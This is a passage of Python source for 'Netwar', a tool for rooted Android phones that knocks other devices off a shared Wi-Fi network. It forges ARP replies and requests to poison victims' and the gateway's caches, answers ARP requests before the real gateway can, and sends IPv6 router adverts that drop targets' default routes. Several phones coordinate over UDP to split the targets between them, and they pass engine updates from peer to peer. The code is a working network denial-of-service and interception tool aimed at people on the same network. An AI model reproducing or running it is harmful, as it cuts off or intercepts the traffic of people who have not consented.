        shell("iptables -X %s >/dev/null 2>&1" % self.CHAIN)
        self.up = False
        try:
            os.unlink(self.MARK)
        except OSError:
            pass
        return True


class BgQuiet(object):
    """Kill cached/background app processes while Netwar runs (Android).

    Only processes the system already treats as killable are touched
    (`am kill` / `am kill-all`). Nothing is disabled or force-stopped, so
    Android restarts an app the moment a broadcast, service or the user needs
    it - quitting Netwar therefore needs no undo, and a hard kill can never
    leave the phone with dead apps.
    """

    PROTECT = ("com.termux", "com.topjohnwu.magisk", "com.android.systemui",
               "com.android.launcher", "com.android.settings",
               "com.sec.android", "com.motorola", "com.google.android",
               "com.android.inputmethod", "com.samsung")

    def __init__(self, enabled=True):
        self.enabled = enabled
        self.last = 0.0
        self.killed = set()

    def _pkgs(self):
        out = shell("pm list packages -3 2>/dev/null")
        pkgs = []
        for line in out.splitlines():
            line = line.strip()
            if not line.startswith("package:"):
                continue
            p = line[8:].strip()
            if not p or p.startswith(self.PROTECT):
                continue
            if "launcher" in p or "keyboard" in p or "inputmethod" in p:
                continue
            pkgs.append(p)
        return pkgs

    def sweep(self, force=False):
        if not self.enabled or not is_root() or not is_android():
            return 0
        now = time.time()
        if not force and now - self.last < 60.0:
            return 0
        self.last = now
        before = len(self.killed)
        for pkg in self._pkgs():
            # `am kill` only touches that package's background processes and
            # refuses while the app is in the foreground, so whatever the
            # user is looking at - and the terminal running Netwar - stays.
            rc = shell("am kill %s >/dev/null 2>&1; echo $?" % pkg).strip()
            if rc == "0":
                self.killed.add(pkg)
        shell("am kill-all >/dev/null 2>&1")
        return len(self.killed) - before

    def restore(self):
        # `am kill` is not persistent: Android respawns an app as soon as it
        # is needed, so there is nothing to undo (the point of using it).
        return False


def restore_leftover_quiet():
    """Drop a quiet chain left behind by a Netwar that was killed hard."""
    path = QuietMode.MARK
    try:
        with open(path) as f:
            bid = f.read().strip()
    except Exception:
        return
    if bid and bid != boot_id():
        try:
            os.unlink(path)
        except OSError:
            pass
        return
    QuietMode().down()
    log("quiet mode: removed rules left by a killed Netwar")


class RAsuppress(threading.Thread):
    """Tell the targets to drop their IPv6 default route.

    The advertisement goes out as a unicast L2 frame to each target's MAC
    (the IPv6 destination stays ff02::1). Multicasting it to every device
    also reached the attacking phones; on a Wi-Fi driver that loops
    transmitted multicast back to the host, the phone processed its own
    lifetime-0 RA, tore down its IPv6 default route and SystemUI re-rendered
    - seen as the screen / notification shade refreshing mid-attack.
    """

    def __init__(self, info, targets_ref, lock, period=10.0):
        threading.Thread.__init__(self, daemon=True)
        self.info = info
        self.targets_ref = targets_ref
        self.lock = lock
        self.period = period
        self.stop_evt = threading.Event()
        self.sent = 0
        self.src6 = None
        try:
            self.sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW,
                                      socket.htons(ETH_P_IPV6))
            self.sock.bind((info.iface, 0))
            self.src6 = info.link_local()
        except Exception as e:
            log("warning: IPv6 RA suppression disabled (%s)" % e)
            self.sock = None

    def run(self):
        if not self.sock:
            return
        while not self.stop_evt.is_set():
            with self.lock:
                macs = list(self.targets_ref.values())
            for mac in macs:
                try:
                    self.sock.send(ra_frame(self.info.mac, self.src6, mac))
                    self.sent += 1
                except OSError:
                    pass
            self.stop_evt.wait(self.period)

    def stop(self):
        self.stop_evt.set()
        # Withdraw the dead default, so restore leaves no fd00::/64 route.
        try:
            if self.sock and self.src6:
                with self.lock:
                    macs = list(self.targets_ref.values())
                for mac in macs or [None]:
                    try:
                        self.sock.send(ra_frame(self.info.mac, self.src6, mac,
                                                withdraw=True))
                    except OSError:
                        pass
        except Exception:
            pass
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# poisoning engine
# ---------------------------------------------------------------------------

class Poisoner(threading.Thread):
    def __init__(self, info, targets_ref, lock, interval=0.3, jitter=0.1,
                 pair_mode="gateway", on_host=None):
        threading.Thread.__init__(self, daemon=True)
        self.info = info
        self.targets_ref = targets_ref
        self.lock = lock
        self.interval = interval
        self.jitter = jitter
        self.pair_mode = pair_mode
        self.on_host = on_host
        self.sock = ArpSock(info.iface)
        self.sock.sock.setblocking(False)
        self.stop_evt = threading.Event()
        self.paused = False
        self.cycles = 0
        self.rearp = {}          # mac -> rapid re-ARPs despite our answer
        self._reply_at = {}      # mac -> when we last answered its ARP
        self.unpoisonable = set()
        self._warned_full = False

    def _to_victim(self, ip, mac):
        return arp_frame(mac, self.info.mac, ARP_REP, self.info.mac,
                         self.info.gw_ip, mac, ip)

    def _to_gateway(self, ip, mac):
        return arp_frame(self.info.gw_mac, self.info.mac, ARP_REP,
                         self.info.mac, ip, self.info.gw_mac, self.info.gw_ip)

    def _to_peer(self, ip, mac, peer_ip):
        return arp_frame(mac, self.info.mac, ARP_REP, self.info.mac,
                         peer_ip, mac, ip)

    def _to_victim_req(self, ip, mac):
        """A forged request refreshes a REACHABLE neighbour entry too.

        Some Android/Linux stacks ignore an unsolicited reply while their
        gateway entry is still valid, so the victim kept using the real
        gateway. A request "from the gateway" carries the same sender claim
        and is processed as a normal sender update, which makes it stick.
        """
        return arp_frame(mac, self.info.mac, ARP_REQ, self.info.mac,
                         self.info.gw_ip, ZERO_MAC, ip)

    def poison(self, ip, mac, peers=None):
        self.sock.send(self._to_victim(ip, mac))
        self.sock.send(self._to_gateway(ip, mac))
        self.sock.send(self._to_victim_req(ip, mac))
        if self.pair_mode == "full":
            for peer_ip, _pm in (peers or []):
                if peer_ip != ip:
                    self.sock.send(self._to_peer(ip, mac, peer_ip))
        # No per-target sleep: the cycle already ends with interval + jitter.
        # A sleep here made one pass cost seconds at 200 targets.

    def _restore_frames(self, ip, mac):
        # Every Ethernet source is OUR real MAC. A frame whose Ethernet
        # source is the gateway's or victim's MAC is dropped by the AP
        # (source-MAC validation), so the real MAC may only appear inside
        # the ARP payload, never in the 802.3 header. The forged request is
        # what repairs a REACHABLE entry, exactly as _to_victim_req() made
        # the forged claim stick in the first place.
        return [
            arp_frame(mac, self.info.mac, ARP_REQ, self.info.gw_mac,
                      self.info.gw_ip, ZERO_MAC, ip),
            arp_frame(mac, self.info.mac, ARP_REP, self.info.gw_mac,
                      self.info.gw_ip, mac, ip),
            arp_frame(self.info.gw_mac, self.info.mac, ARP_REQ, mac, ip,
                      ZERO_MAC, self.info.gw_ip),
            arp_frame(self.info.gw_mac, self.info.mac, ARP_REP, mac, ip,
                      self.info.gw_mac, self.info.gw_ip),
            arp_frame(BCAST_MAC, self.info.mac, ARP_REP, mac, ip,
                      BCAST_MAC, ip),
        ]

    def restore_many(self, items, rounds=5):
        """Re-announce real MACs for many hosts, one pacing sleep per round.

        Restoring 200 hosts one at a time with a sleep after each took minutes
        (and timed out the control client). All frames for a round are sent
        back to back, so the cost is rounds, not targets.
        """
        frames = []
        for ip, mac in items:
            if mac:
                frames.extend(self._restore_frames(ip, mac))
        if not frames:
            return 0
        for _ in range(rounds):
            for f in frames:
                self.sock.send(f)
            time.sleep(0.12)
        return len(frames)

    def restore(self, ip, mac, rounds=5):
        return self.restore_many([(ip, mac)], rounds=rounds)

    def _drain(self, snap):
        """Answer ARP requests for the gateway before the real one can.

        Refreshing only on the cycle interval lost the race whenever a
        victim's ARP entry went stale: the real gateway answered first, the
        victim talked to it directly, and a cut looked like a slow network
        instead of a block. Every request seen here is answered immediately,
        and the gateway's requests for a victim get our MAC too.
        """
        by_mac = {mac: ip for ip, mac in snap.items()}
        gw, gw_mac = self.info.gw_ip, self.info.gw_mac
        for _ in range(512):
            try:
                data = self.sock.sock.recv(2048)
            except (BlockingIOError, OSError):
                return
            if len(data) < 42:
                continue
            if struct.unpack("!H", data[12:14])[0] != ETH_P_ARP:
                continue
            if struct.unpack("!H", data[20:22])[0] != ARP_REQ:
                continue
            sha = bytes_to_mac(data[22:28])
            spa = socket.inet_ntoa(data[28:32])
            tpa = socket.inet_ntoa(data[38:42])
            on_host = getattr(self, "on_host", None)
            if on_host is not None:
                try:
                    on_host(spa, sha)
                except Exception:
                    pass
            now = time.time()
            if tpa == gw and sha in by_mac:
                # a target asking for the gateway: claim it right now
                if now - self._reply_at.get(sha, 0.0) < 0.04:
                    continue
                prev = self._reply_at.get(sha, 0.0)
                self.rearp[sha] = (self.rearp.get(sha, 0) + 1
                                   if now - prev < 1.5 else 1)
                self._reply_at[sha] = now
                ip = by_mac[sha]
                self.sock.send(self._to_victim(ip, sha))
                self.sock.send(self._to_gateway(ip, sha))
            elif sha == gw_mac and tpa in snap:
                # the gateway asking who has a victim: same claim
                mac = snap[tpa]
                if now - self._reply_at.get(mac, 0.0) < 0.04:
                    continue
                self._reply_at[mac] = now
                self.sock.send(self._to_gateway(tpa, mac))

    def _wait(self, seconds):
        """Sleep in short slices so ARP requests are answered as they land."""
        end = time.time() + seconds
        while not self.stop_evt.is_set():
            left = end - time.time()
            if left <= 0:
                return
            if self.paused:
                self.stop_evt.wait(left)
                return
            with self.lock:
                snap = dict(self.targets_ref)
            if snap:
                self._drain(snap)
            self.stop_evt.wait(min(left, 0.05))

    def run(self):
        while not self.stop_evt.is_set():
            try:
                if not self.paused:
                    with self.lock:
                        snap = list(self.targets_ref.items())
                    if snap:
                        if self.pair_mode == "full" and len(snap) > 64 \
                                and not self._warned_full:
                            self._warned_full = True
                            log("warning: --pair-mode full grows with the square "
                                "of the target count - use gateway mode for "
                                "large subnets")
                        peers = [(ip, m) for ip, m in snap]
                        for ip, mac in snap:
                            if self.stop_evt.is_set():
                                break
                            self.poison(ip, mac, peers)
                        self.cycles += 1
                        self._drain(dict(snap))
                        for mac, n in list(self.rearp.items()):
                            if n >= 5 and mac not in self.unpoisonable:
                                self.unpoisonable.add(mac)
                                log("UNPOISONABLE: %s keeps re-ARPing for the "
                                    "gateway (static entry or 802.1X?)" % mac)
                            if n >= 20:
                                self.rearp[mac] = 0
            except Exception as e:
                # never let one bad cycle kill the whole cut
                log("poison cycle failed: %s (continuing)" % e)
                time.sleep(0.5)
            self._wait(self.interval + random.uniform(0, self.jitter))

    def stop(self):
        self.stop_evt.set()
        try:
            self.join(timeout=3)
        except Exception:
            pass
        self.sock.close()


# ---------------------------------------------------------------------------
# multi-agent coordination
# ---------------------------------------------------------------------------

class Coordinator(threading.Thread):
    def __init__(self, info, agent_id, broadcast_addrs):
        threading.Thread.__init__(self, daemon=True)
        self.info = info
        self.agent_id = agent_id
        self.bcast = broadcast_addrs
        self.peers = {}
        self.known = {}           # every phone id we have been told about
        self.first_seen = {}
        self.lock = threading.Lock()
        self.stop_evt = threading.Event()
        self.caps = {}            # agent id -> "cut" | "scan"
        self.dup_ids = set()      # ids claiming OUR address (second daemon)
        self.can_cut = True
        self.kind = "phone"       # su-phone | phone | laptop
        self.mode, self.ntargets = "cut", 0
        # START is an event, not a state: each start gets a fresh token, and a
        # phone adopts it at most once. Broadcasting "state=attack" instead
        # made STOP and START fight each other forever.
        self.start_epoch = ""
        self._seen_epoch = ""
        self.last_epoch_seen = ""
        # Every start token ever heard. A token is adopted once, ever: a peer
        # that missed STOP (asleep, or filtered) keeps re-sending the token it
        # started with, and "only compare the last one" let it restart a phone
        # the user had explicitly stopped.
        self.epochs_seen = set()
        self._epoch_order = []
        # Session tokens that were STOPPED. They ride on every heartbeat so a
        # phone that missed the STOP broadcast (screen off, power save) still
        # learns the session is over instead of cutting on.
        self.stopped_epochs = []
        self.on_stop_epoch = None
        self.on_peer = None
        # A device the user just stopped must not be dragged back in by a
        # peer that missed the STOP: heartbeat-adopted STARTs are ignored
        # until this time, while an explicit START broadcast still works.
        self.suppress_start_until = 0.0
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        self.sock.settimeout(0.5)
        try:
            self.sock.bind(("", COORD_PORT))
        except OSError as e:
            log("warning: cannot bind UDP/%d (%s)" % (COORD_PORT, e))

    def _payload(self):
        return json.dumps({
            "magic": COORD_MAGIC, "id": self.agent_id, "ip": self.info.ip,
            "mac": self.info.mac, "mode": self.mode, "n": self.ntargets,
            "state": getattr(self, "state", "ready"), "ts": time.time(),
            "epoch": getattr(self, "start_epoch", ""), "ver": VERSION,
            # A sensor cannot forge ARP; it must not take a shard.
            "cap": "cut" if getattr(self, "can_cut", True) else "scan",
            "kind": getattr(self, "kind", "phone"),
            "caps": dict(self.caps),
            # the network this device is cutting; the dashboards print it
            "ssid": getattr(self.info, "ssid", "") or "",
            # The whole roster, not just "hello": a phone that only hears one
            # of the others would otherwise compute a different index.
            "roster": self.agent_ids(),
            # Ended sessions, so a phone that missed STOP catches up.
            "stopped": list(self.stopped_epochs[-16:]),
        }).encode()

    def note_epoch(self, ep):
        """Remember a START token; True only the first time it is seen.

        The set is bounded by insertion order. It used to be replaced by
        just the newest token at 64 entries, which made every older token
        look new again - a peer that missed a STOP could then restart a
        phone the user had stopped.
        """
        if not ep or ep in self.epochs_seen:
            return False
        self.epochs_seen.add(ep)
        self._epoch_order.append(ep)
        while len(self._epoch_order) > 512:
            self.epochs_seen.discard(self._epoch_order.pop(0))
        return True

    def note_stopped(self, ep):
        """Remember that session `ep` was stopped, for heartbeat relay."""
        if not ep:
            return
        with self.lock:
            if ep in self.stopped_epochs:
                self.stopped_epochs.remove(ep)
            self.stopped_epochs.append(ep)
            del self.stopped_epochs[:-16]

    def adopt_start(self, ep, pid=None, ip=None):
        """Adopt the START token carried by a heartbeat (self-healing)."""
        if not self.note_epoch(ep):
            return False
        if getattr(self, "state", "ready") == "attack":
            return False
        if time.time() < self.suppress_start_until:
            return False
        cb = getattr(self, "on_cmd", None)
        if cb is None:
            return False
        # Hand the origin token back instead of minting a new one: two
        # devices that stop and adopt each other's token used to generate a
        # fresh token on every adoption and ping-pong back into ATTACK.
        cb("start", pid, ip, ep)
        return True

    def _rx(self):
        while not self.stop_evt.is_set():
            try:
                data, addr = self.sock.recvfrom(2048)
            except socket.timeout:
                continue
            except OSError:
                if self.stop_evt.is_set():
                    return
                time.sleep(0.2)
                continue
            try:
                msg = json.loads(data.decode("utf-8", "replace"))
            except Exception:
                continue
            if msg.get("magic") != COORD_MAGIC:
                continue
            mid = msg.get("id")
            cap = msg.get("cap")
            if mid and cap in ("cut", "scan"):
                with self.lock:
                    self.caps[mid] = cap
            caps = msg.get("caps")
            if isinstance(caps, dict):
                with self.lock:
                    for k, v in caps.items():
                        if isinstance(k, str) and v in ("cut", "scan"):
                            self.caps[k] = v
            if msg.get("q") == "who":
                # Answer a discovery probe with the whole heartbeat, not just
                # an id. Some APs drop broadcast between clients, so this
                # unicast reply is the only way a peer learns who we are.
                try:
                    reply = json.loads(self._payload().decode("utf-8"))
                    reply["a"] = "agent"
                    self.sock.sendto(json.dumps(reply).encode(), addr)
                except (OSError, ValueError):
                    pass
                continue
            pid = msg.get("id")
            if not pid or pid == self.agent_id:
                # A packet with our magic but no id used to raise KeyError in
                # this thread, which silently stopped every later heartbeat.
                continue
            if msg.get("q") == "cmd":
                cb = getattr(self, "on_cmd", None)
                if cb is not None:
                    try:
                        # A STOP can arrive as a command or as the stopped
                        # list on a heartbeat; honour both. The epoch is
                        # carried into START so every device adopts the same
                        # session token - that is what lets the board's next
                        # heartbeat finish a STOP whose packet was lost.
                        for sep in (msg.get("stopped") or []):
                            if isinstance(sep, str) and sep and \
                                    sep == getattr(self, "start_epoch", ""):
                                stop_cb = getattr(self, "on_stop_epoch", None)
                                if stop_cb is not None:
                                    stop_cb(sep, msg.get("id"), msg.get("ip"))
                        cb(msg.get("cmd"), msg.get("id"), msg.get("ip"),
                           msg.get("epoch"))
                    except Exception as e:
                        log("command %r failed: %s" % (msg.get("cmd"), e))
                continue
            # A phone that re-associates re-randomizes its Wi-Fi MAC and gets
            # a new lease; a daemon that is still running then advertises its
            # old address. The packet source is the address we can actually
            # reach, so it wins over the payload - otherwise every reconnect
            # leaves the phone's former self in every lobby as a phantom
            # device.
            src = addr[0] if addr else ""
            ip = src or msg.get("ip") or ""
            mac = (msg.get("mac") or "").lower()
            if not ip or not mac:
                continue
            if ip == self.info.ip or mac == self.info.mac:
                # another daemon on this very machine (root + Termux user):
                # never list it as a separate device or give it a shard
                with self.lock:
                    self.dup_ids.add(pid)
                continue
            try:
                if ipaddress.ip_address(ip) not in self.info.net:
                    continue
            except ValueError:
                continue
            msg["ip"] = ip
            msg["mac"] = mac
            msg["_src"] = src
            with self.lock:
                # one row per address: an identity that changed must not
                # linger as a second device from the same IP
                for other, pv in list(self.peers.items()):
                    if other != pid and pv.get("ip") == ip:
                        del self.peers[other]
                        self.known.pop(other, None)
                if pid not in self.peers:
                    self.first_seen[pid] = time.time()
                # Liveness is judged on OUR clock. "ts" comes from the other
                # phone, and a few seconds of clock skew there would expire a
                # perfectly alive peer - one phone would then re-take every
                # target and the two would fight over the same devices.
                msg["_rx"] = time.time()
                self.peers[pid] = msg
            # Every peer, not only cutters, is a lobby member that must never
            # become a target. The board is the dashboard page itself.
            peer_cb = getattr(self, "on_peer", None)
            if peer_cb is not None:
                try:
                    peer_cb(msg)
                except Exception:
                    pass
            # STOP rides on heartbeats for the same reason START does: the
            # one-shot broadcast is easy to miss while a phone is dozing.
            stop_eps = msg.get("stopped")
            if isinstance(stop_eps, list):
                cur = getattr(self, "start_epoch", "")
                for sep in stop_eps:
                    if not isinstance(sep, str) or not sep:
                        continue
                    self.note_stopped(sep)
                    # a stopped session must never be adopted as a START
                    self.note_epoch(sep)
                    if sep == cur:
                        cb = getattr(self, "on_stop_epoch", None)
                        if cb is not None:
                            try:
                                cb(sep, pid, msg.get("ip"))
                            except Exception as e:
                                log("stop adoption failed: %s" % e)
            # START is one broadcast packet: if it is lost, or this phone could
            # not resolve the gateway that second, it would sit in the lobby
            # while everyone else attacks. Carrying a start token on every
            # heartbeat makes START self-healing, while "seen" tracking stops
            # a phone that was explicitly STOPPED from being dragged back in.
            ep = msg.get("epoch") or ""
            if ep:
                self.last_epoch_seen = ep
                try:
                    self.adopt_start(ep, pid, msg.get("ip"))
                except Exception as e:
                    log("adopt start failed: %s" % e)

    def run(self):
        threading.Thread(target=self._rx, daemon=True).start()
        last_who = 0.0
        while not self.stop_evt.is_set():
            pkt = self._payload()
            # Broadcast plus unicast: an AP that filters broadcast between
            # clients leaves both sides convinced they are alone, but direct
            # packets still get through.
            addrs = set(self.bcast)
            with self.lock:
                for p in self.peers.values():
                    pip = p.get("ip")
                    if pip:
                        addrs.add(pip)
            for addr in addrs:
                try:
                    self.sock.sendto(pkt, (addr, COORD_PORT))
                except OSError:
                    pass
            now = time.time()
            if now - last_who >= 10.0:
                last_who = now
                self.solicit()
            self.stop_evt.wait(2.0)

    def solicit(self):
        """Ask every address on the subnet who is running Netwar.

        The replies are unicast and carry a full heartbeat, so the lobby comes
        together even when the AP drops broadcast heartbeats in one or both
        directions. A /24 costs 254 tiny packets every 5 s.
        """
        probe = json.dumps({"magic": COORD_MAGIC, "q": "who"}).encode()
        todo, sent = [self.info.bcast], 0
        for ip in self.info.net.hosts():
            if sent >= 1024:
                break
            sip = str(ip)
            if sip == self.info.ip:
                continue
            todo.append(sip)
            sent += 1
        for ip in todo:
            try:
                self.sock.sendto(probe, (ip, COORD_PORT))
            except OSError:
                pass

    def alive(self, ttl=12.0):
        # 12s, not 8s: a phone with the screen off filters broadcast frames in
        # Wi-Fi power save, so heartbeats can go missing for several seconds
        # without the phone actually being gone. It is short enough that a
        # device which left or changed address drops out of the lobby quickly.
        now = time.time()
        with self.lock:
            for k in [k for k, v in self.peers.items()
                      if now - float(v.get("_rx") or v.get("ts") or 0) > ttl]:
                del self.peers[k]
            # One row per address: a daemon that changed identity can leave
            # two ids behind for the same device, and only one of them is the
            # device that is actually there.
            best = {}
            for pid, v in self.peers.items():
                ip = v.get("ip") or pid
                cur = best.get(ip)
                if cur is None or float(v.get("_rx") or 0) > \
                        float(cur[1].get("_rx") or 0):
                    best[ip] = (pid, v)
            return {pid: v for pid, v in best.values()}

    def _note_roster(self, ids, seen=None):
        """Remember every phone a peer knows about, not just that peer.

        Broadcast UDP is not symmetric on Wi-Fi: one phone can hear a second
        but not a third. Deriving the shard from "who I hear" then gives two
        phones the same index - one shard is cut twice and another is cut by
        nobody. Relaying the roster in every heartbeat means one working link
        is enough for every phone to compute the same split.
        """
        if not isinstance(ids, (list, tuple)):
            return
        now = float(seen or time.time())
        with self.lock:
            for pid in ids:
                if isinstance(pid, str) and pid:
                    self.known[pid] = max(now, self.known.get(pid, 0.0))

    def agent_ids(self, cutters=False):
        # Only devices heard right now take a shard. Relay-only roster ids were
        # needed when broadcast was the only discovery path, but they also kept
        # dead identities alive for up to 45 s each time a peer gossiped them,
        # which showed up as phantom members in the split. Unicast discovery
        # keeps everyone in the list without them.
        alive = self.alive()
        with self.lock:
            ids = {self.agent_id} | set(alive)
            ids -= set(getattr(self, "dup_ids", ()))
            if cutters:
                # a sensor has no raw socket: giving it a shard would leave
                # those targets uncut forever
                caps = getattr(self, "caps", {})
                ids = {pid for pid in ids
                       if caps.get(pid, "cut") != "scan"}
            return sorted(ids)

    def peer_ip_macs(self):
        return {p.get("ip"): p.get("mac") for p in self.alive().values()}

    def joined_ago(self, pid):
        t = self.first_seen.get(pid)
        return human_dur(time.time() - t) if t else "-"

    def npeers(self):
        return len(self.alive())

    def send_cmd(self, cmd):
        """Tell every other agent what to do (used by START on one phone)."""
        pkt = json.dumps({"magic": COORD_MAGIC, "q": "cmd", "cmd": cmd,
                          "id": self.agent_id, "ip": self.info.ip,
                          "epoch": getattr(self, "start_epoch", ""),
                          "stopped": list(getattr(self, "stopped_epochs", [])[-8:]),
                          "ts": time.time()}).encode()
        # Unicast to every peer as well as broadcast: an AP that filters
        # broadcast between clients would otherwise swallow START/STOP,
        # which is what made the dashboard buttons look unreliable.
        addrs = set(self.bcast)
        with self.lock:
            for p in self.peers.values():
                pip = p.get("ip")
                if pip:
                    addrs.add(pip)
        for _ in range(5):
            for addr in addrs:
                try:
                    self.sock.sendto(pkt, (addr, COORD_PORT))
                except OSError:
                    pass
            time.sleep(0.25)

    def stop(self):
        self.stop_evt.set()
        try:
            self.sock.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# peer-to-peer engine update
# ---------------------------------------------------------------------------

class UpdateServer(threading.Thread):
    """Offer this phone's engine to older Netwar phones on the same Wi-Fi.

    Every daemon serves its own file on TCP UPDATE_PORT; the client side is
    Daemon.auto_update(), which only pulls from a peer whose heartbeat reports
    a higher version.
    """

    def __init__(self, path=None):
        threading.Thread.__init__(self, daemon=True)
        self.path = path or engine_path()
        self.stop_evt = threading.Event()
        self.srv = None
        try:
            self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.srv.bind(("", UPDATE_PORT))
            self.srv.listen(4)
            self.srv.settimeout(0.5)
        except OSError as e:
            log("warning: update server disabled (%s)" % e)
            self.srv = None

    def run(self):
        if self.srv is None:
            # the port is taken by another daemon: nothing to serve, and this
            # must not raise in a thread that nobody joins
            return
        while not self.stop_evt.is_set():
            try:
                conn, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            try:
                conn.settimeout(5)
                req = b""
                while len(req) < len(UPDATE_MAGIC) + 4:
                    chunk = conn.recv(32)
                    if not chunk:
                        break
                    req += chunk
                if req != UPDATE_MAGIC + b"GET\n":
                    continue
                with open(self.path, "rb") as f:
                    data = f.read(UPDATE_MAX + 1)
                if len(data) > UPDATE_MAX:
                    continue
                conn.sendall(UPDATE_MAGIC + struct.pack("!I", len(data)) + data)
            except Exception:
                pass
            finally:
                try:
                    conn.close()
                except Exception:
                    pass

    def stop(self):
        self.stop_evt.set()
        try:
            if self.srv:
                self.srv.close()
        except Exception:
            pass


def fetch_engine(ip, timeout=8.0):
    """Ask a peer for its engine; returns bytes or None."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((ip, UPDATE_PORT))
        s.sendall(UPDATE_MAGIC + b"GET\n")
        buf = b""
        need = len(UPDATE_MAGIC) + 4
        while len(buf) < need:
            chunk = s.recv(4096)
            if not chunk:
                return None
            buf += chunk
        if not buf.startswith(UPDATE_MAGIC):
            return None
        n = struct.unpack("!I", buf[len(UPDATE_MAGIC):need])[0]
        if n <= 0 or n > UPDATE_MAX:
            return None
        data = buf[need:]
        while len(data) < n:
            chunk = s.recv(min(65536, n - len(data)))
            if not chunk:
                return None
            data += chunk
        return data[:n]
    except OSError:
        return None
    finally:
        try:
            s.close()
        except Exception:
            pass


class HostServer(threading.Thread):
    """Serve this phone's candidate list to the other Netwar phones.

    Each phone's sweep sees a slightly different set of hosts (power save,
    broadcast filtering, a different neighbour table), so the lobby showed a
    different "all" count everywhere and the positional split could drift.
    Peers fetch this list before every reconcile and merge it, so every phone
    ranks and cuts the same hosts.
    """

    def __init__(self, daemon_ref):
        threading.Thread.__init__(self, daemon=True)
        self.d = daemon_ref
        self.stop_evt = threading.Event()
        self.srv = None
        try:
            self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.srv.bind(("", HOST_PORT))
            self.srv.listen(4)
            self.srv.settimeout(0.5)
        except OSError as e:
            log("warning: host list server disabled (%s)" % e)
            self.srv = None

    def run(self):
        if self.srv is None:
            # the port is taken by another daemon: nothing to serve, and this
            # must not raise in a thread that nobody joins
            return
        while not self.stop_evt.is_set():
            try:
                conn, _ = self.srv.accept()
            except socket.timeout:
                continue
            except OSError:
                return
            try:
                conn.settimeout(5)
                req = b""
                while len(req) < len(HOST_MAGIC):
                    chunk = conn.recv(len(HOST_MAGIC) - len(req))
                    if not chunk:
                        break
                    req += chunk
                if req != HOST_MAGIC:
                    continue
                # only this sweep's own observations: serving the merged set
                # would let a stale host circulate between the phones forever
                data = json.dumps(getattr(self.d, "_fresh", {})).encode()
                if len(data) > HOST_MAX:
                    continue
                conn.sendall(HOST_MAGIC + struct.pack("!I", len(data)) + data)
            except Exception:
                pass
            finally:
                try:
                    conn.close()
                except Exception:
                    pass

    def stop(self):
        self.stop_evt.set()
        try:
            if self.srv:
                self.srv.close()
        except Exception:
            pass


def fetch_hosts(ip, timeout=0.6):
    """Ask a peer for the hosts it saw this sweep; returns {ip: mac} or {}."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.connect((ip, HOST_PORT))
        s.sendall(HOST_MAGIC)
        buf = b""
        need = len(HOST_MAGIC) + 4
        while len(buf) < need:
            chunk = s.recv(4096)
            if not chunk:
                return {}
            buf += chunk
        if not buf.startswith(HOST_MAGIC):
            return {}
        n = struct.unpack("!I", buf[len(HOST_MAGIC):need])[0]
        if n <= 0 or n > HOST_MAX:
            return {}
        data = buf[need:]
        while len(data) < n:
            chunk = s.recv(min(65536, n - len(data)))
            if not chunk:
                return {}
            data += chunk
        obj = json.loads(data[:n].decode("utf-8", "replace"))
        if not isinstance(obj, dict):
            return {}
        out = {}
        for pip, mac in obj.items():
            if isinstance(pip, str) and isinstance(mac, str) and \
                    re.match(r"^[0-9a-f:]{17}$", mac.lower()) and \
                    mac != ZERO_MAC:
                out[pip] = mac.lower()
        return out
    except Exception:
        return {}
    finally:
        try:
            s.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# volume-key control
# ---------------------------------------------------------------------------

KEY_VOLUP, KEY_VOLDOWN = 115, 114
KEY_POWER = 116
EVIOCGRAB = 0x40044590          # _IOW('E', 0x90, int)
KEY_FORWARD = {                 # keys sharing the rocker device -> Android code
    116: 26,                    # power
    158: 4,                     # back
    172: 3, 102: 3,             # home
    139: 82,                    # menu
    580: 187,                   # app switch
}


def _ev_ioc(nr, size):
    """EVIOCG* ioctl number: _IOC(_IOC_READ, 'E', nr, size)."""
    return (2 << 30) | (size << 16) | (0x45 << 8) | nr


def _key_bit(buf, n):
    return n // 8 < len(buf) and bool(buf[n // 8] & (1 << (n % 8)))


class VolumeKeys(threading.Thread):
    """Volume up = START, volume down = STOP while Netwar is running.

    The input device that carries the volume rocker is grabbed with
    EVIOCGRAB, so Android never sees those presses and the volume really does
    not move. Other keys on the same device (usually power) are re-injected
    through the input manager so grabbing the rocker cannot block them.
    """

    def __init__(self, daemon_ref):
        threading.Thread.__init__(self, daemon=True)
        self.d = daemon_ref
        self.stop_evt = threading.Event()
        self.fds = {}             # fd -> device label
        self._last_press = {}     # key code -> last accepted press

    def _devices(self):
        """Open and grab every input device that reports a volume key."""
        if fcntl is None:
            return
        for path in sorted(glob.glob("/dev/input/event*")):
            try:
                fd = os.open(path, os.O_RDONLY | os.O_NONBLOCK)
            except OSError:
                continue
            try:
                keys = bytearray(96)          # KEY_MAX 0x2ff -> 96 bytes
                fcntl.ioctl(fd, _ev_ioc(0x21, len(keys)), keys)
                if not (_key_bit(keys, KEY_VOLUP) or
                        _key_bit(keys, KEY_VOLDOWN)):
                    os.close(fd)
                    continue
                name = bytearray(80)
                try:
                    fcntl.ioctl(fd, _ev_ioc(0x06, len(name)), name)
                    label = name.split(b"\0")[0].decode("utf-8", "replace")
                except OSError:
                    label = path
                if _key_bit(keys, KEY_POWER) and not self._input_bin():
                    # Grabbing a device that also carries POWER without a way
                    # to re-inject it would leave the phone unable to sleep.
                    log("volume keys: %s also carries POWER and `input` is "
                        "missing - not grabbing it" % path)
                    os.close(fd)
                    continue
                fcntl.ioctl(fd, EVIOCGRAB, struct.pack("i", 1))
                self.fds[fd] = label
                log("volume keys: grabbed %s (%s) - vol+ starts, vol- stops"
                    % (label, path))
            except OSError as e:
